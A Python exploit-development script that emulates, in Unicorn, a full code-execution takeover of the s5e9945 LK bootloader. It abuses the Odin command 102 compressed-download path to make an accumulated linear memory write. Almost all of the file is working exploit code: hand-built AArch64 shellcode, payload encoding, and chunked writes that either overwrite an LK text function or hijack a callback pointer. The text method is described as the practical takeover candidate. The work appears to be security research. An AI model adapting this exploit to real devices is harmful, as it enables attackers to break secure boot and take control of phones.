#!/usr/bin/env python3
"""Offline end-to-end takeover model for the s5e9945 EZIF LK write primitive.

Drives the real process_dn_rx -> op102 sub5/sub6/sub7 -> v3_smp worker path
while keeping the worker's accumulated total live across jobs.

Two takeover proofs are provided:

* ``callback`` -- schedules the accumulated linear write all the way to the
  v3_smp callback slot ``0xf4f318f8`` and triggers ``blr x9`` (0xccd5c).
  Reaching that slot crosses mutable BSS, so the final job writes back a live
  snapshot of the BSS window with only the callback pointer changed.  This
  proves the primitive's reach but is not directly device-viable without a
  way to preserve runtime BSS.

* ``text`` -- stops before BSS and overwrites the LK text function at
  ``0xf486e12c`` (called by the worker only after the final job is copied).
  Everything before the target is restored from the immutable LK image, so
  no runtime state is destroyed.  This requires no executable staging area
  and is the practical offline takeover candidate.
"""
import argparse
import struct
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from cmd102_harness import (  # noqa: E402
    Cmd102Harness, LK_BASE, V3_CB,
)
from unicorn.arm64_const import UC_ARM64_REG_PC  # noqa: E402

DEST_BASE = 0xC8000000
LK_OFF = LK_BASE - DEST_BASE                 # 0x2c800000
LK_SIZE = 0x400000
BSS_BASE = 0xF4C00000
MAX_JOB_OUT = 0x1E00000                      # worker limit: arg1 < 0x1e00001
CHUNK = 0x20000
TEXT_TARGET = LK_BASE + 0x6E12C              # post-copy completion call in worker
SHELLCODE_ADDR = 0x880020000                 # scratch staging page (RWX in Unicorn)
SENTINEL = 0x8E1000000
SENTINEL_VALUE = 0xDEADBEEF


def _shellcode(return_kind, sentinel=SENTINEL):
    """Build 32-byte AArch64 sentinel payload (no stack use)."""
    words = [
        0x58000000 | (6 << 5) | 9,               # ldr x9, literal[0x18]
        0x52800000 | (0xBEEF << 5) | 10,         # movz w10, #0xbeef
        0x72A00000 | (0xDEAD << 5) | 10,         # movk w10, #0xdead, lsl #16
        0xB9000000 | (9 << 5) | 10,              # str w10, [x9]
        (0xF9401000 if return_kind == "callback" # ldr x0, [x0, #0x20]
         else 0x2A1F03E0),                       # mov w0, wzr
        0xD65F03C0,                              # ret
    ]
    return b"".join(struct.pack("<I", word) for word in words) + \
        struct.pack("<Q", sentinel)


def encode_raw_payload(data):
    """Encode a byte stream as v3_smp raw blocks (header bit31 = raw)."""
    payload = bytearray()
    for off in range(0, len(data), 0x100000):
        part = data[off:off + 0x100000]
        payload += struct.pack("<I", 0x80000000 | len(part))
        payload += part
    declared = (len(payload) + CHUNK - 1) & ~(CHUNK - 1)
    payload += bytes(declared - len(payload))
    return bytes(payload), len(data), declared


def build_stream_chunk(offset, length, preserved, target=None, code=b""):
    """Return bytes written at DEST_BASE+offset, restoring immutable LK bytes."""
    out = bytearray(length)
    lk_lo = max(offset, LK_OFF)
    lk_hi = min(offset + length, LK_OFF + len(preserved))
    if lk_lo < lk_hi:
        out[lk_lo - offset:lk_hi - offset] = \
            preserved[lk_lo - LK_OFF:lk_hi - LK_OFF]
    if target is not None and code:
        target_off = target - DEST_BASE
        code_lo = max(offset, target_off)
        code_hi = min(offset + length, target_off + len(code))
        if code_lo < code_hi:
            out[code_lo - offset:code_hi - offset] = \
                code[code_lo - target_off:code_hi - target_off]
    return bytes(out)


def setup_harness(lk, pit):
    h = Cmd102Harness(lk, pit)
    h.seed_v3smp()
    h.init_odin_session()
    h._legacy_getbuf = False
    h.trace_memcpy = False
    h.boot_v3_worker()
    dev, ident = h.partition("BOOT")
    h.odin_command(102, 5)                   # compressed mode (ctx mode = 5)
    h.map_region(SENTINEL, 0x1000)
    h.w32(SENTINEL, 0)
    return h, dev, ident


def stage_and_enqueue(h, data, dev, ident, last):
    payload, out_size, declared = encode_raw_payload(data)
    h.odin_command(102, 6, (declared,))
    h.stage_receive(payload)
    h.odin_command(102, 7, (0, out_size, 0, dev, ident, last))
    return payload, out_size, declared


def run_text_takeover(lk, pit, verbose=True):
    h, dev, ident = setup_harness(lk, pit)
    code = _shellcode("text")
    preserved = h.raw
    target_off = TEXT_TARGET - DEST_BASE
    total = target_off + len(code)
    jobs = (total + MAX_JOB_OUT - 1) // MAX_JOB_OUT
    off = 0
    job = 0
    t0 = time.monotonic()
    while off < total:
        length = min(MAX_JOB_OUT, total - off)
        last = 1 if off + length == total else 0
        chunk = build_stream_chunk(off, length, preserved,
                                   TEXT_TARGET, code)
        stage_and_enqueue(h, chunk, dev, ident, last)
        if last:
            # 0xf486e12c is the worker's final-job completion call.  Let the
            # overwritten code run there rather than the harness stub.
            h.disable_stub("sendpkt")
        h.events = []
        popped = h.step_v3_worker(count=100_000_000)
        job += 1
        if verbose and (job % 6 == 0 or last):
            print(f"  text job {job}/{jobs} off={off:#x} len={length:#x} "
                  f"last={last} popped={popped}", flush=True)
        if not popped:
            raise RuntimeError(f"worker did not consume job {job}")
        off += length

    sentinel = h.u32(SENTINEL)
    at_target = bytes(h.uc.mem_read(TEXT_TARGET, len(code)))
    pc = h.uc.reg_read(UC_ARM64_REG_PC) - LK_BASE
    ok = (sentinel == SENTINEL_VALUE and at_target == code
          and pc == 0xCC9A8)
    if verbose:
        print(f"text takeover: jobs={job} total={total:#x} "
              f"time={time.monotonic()-t0:.2f}s sentinel={sentinel:#x} "
              f"pc={pc:#x} ok={ok}")
    return ok, h


def run_callback_takeover(lk, pit, verbose=True):
    h, dev, ident = setup_harness(lk, pit)
    code = _shellcode("callback")
    preserved = h.raw
    total_to_bss = BSS_BASE - DEST_BASE
    jobs_expected = (total_to_bss + MAX_JOB_OUT - 1) // MAX_JOB_OUT + 1
    off = 0
    job = 0
    t0 = time.monotonic()

    # 1. Write the whole pre-BSS window, preserving LK image bytes.
    while off < total_to_bss:
        length = min(MAX_JOB_OUT, total_to_bss - off)
        chunk = build_stream_chunk(off, length, preserved)
        stage_and_enqueue(h, chunk, dev, ident, 0)
        h.events = []
        if not h.step_v3_worker(count=100_000_000):
            raise RuntimeError(f"worker did not consume job {job + 1}")
        off += length
        job += 1
        if verbose and job % 6 == 0:
            print(f"  callback prep job {job}/{jobs_expected} "
                  f"off={off:#x}", flush=True)

    # 2. Final job writes the BSS window.  Stage/enqueue with a placeholder,
    #    then substitute the live BSS snapshot (same declared length) into
    #    the ring slot before the worker dequeues it.
    final_len = (V3_CB + 8) - BSS_BASE
    placeholder = bytes(final_len)
    payload, out_size, declared = encode_raw_payload(placeholder)
    h.odin_command(102, 6, (declared,))
    h.stage_receive(payload)
    h.odin_command(102, 7, (0, out_size, 0, dev, ident, 0))

    ring_slot = h.state()["ctx_dest_ptr"]
    snapshot = bytearray(h.uc.mem_read(BSS_BASE, final_len))
    snapshot[V3_CB - BSS_BASE:V3_CB - BSS_BASE + 8] = \
        struct.pack("<Q", SHELLCODE_ADDR)
    payload2, out_size2, declared2 = encode_raw_payload(bytes(snapshot))
    assert out_size2 == final_len and declared2 == declared
    h.uc.mem_write(ring_slot, payload2)
    h.map_region(SHELLCODE_ADDR, 0x1000)
    h.uc.mem_write(SHELLCODE_ADDR, code)

    h.events = []
    popped = h.step_v3_worker(count=100_000_000)
    job += 1
    sentinel = h.u32(SENTINEL)
    cb = h.u64(V3_CB)
    pc = h.uc.reg_read(UC_ARM64_REG_PC) - LK_BASE
    ok = (popped and sentinel == SENTINEL_VALUE and cb == SHELLCODE_ADDR
          and pc == 0xCC9A8)
    if verbose:
        print(f"callback takeover: jobs={job} bss_len={final_len:#x} "
              f"time={time.monotonic()-t0:.2f}s sentinel={sentinel:#x} "
              f"cb={cb:#x} pc={pc:#x} ok={ok}")
    return ok, h


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("lk", type=Path)
    ap.add_argument("--pit", type=Path, required=True)
    ap.add_argument("--mode", choices=("text", "callback", "both"),
                    default="text")
    args = ap.parse_args()
    all_ok = True
    if args.mode in ("text", "both"):
        ok, _ = run_text_takeover(args.lk, args.pit)
        all_ok &= ok
    if args.mode in ("callback", "both"):
        ok, _ = run_callback_takeover(args.lk, args.pit)
        all_ok &= ok
    raise SystemExit(0 if all_ok else 1)


if __name__ == "__main__":
    main()
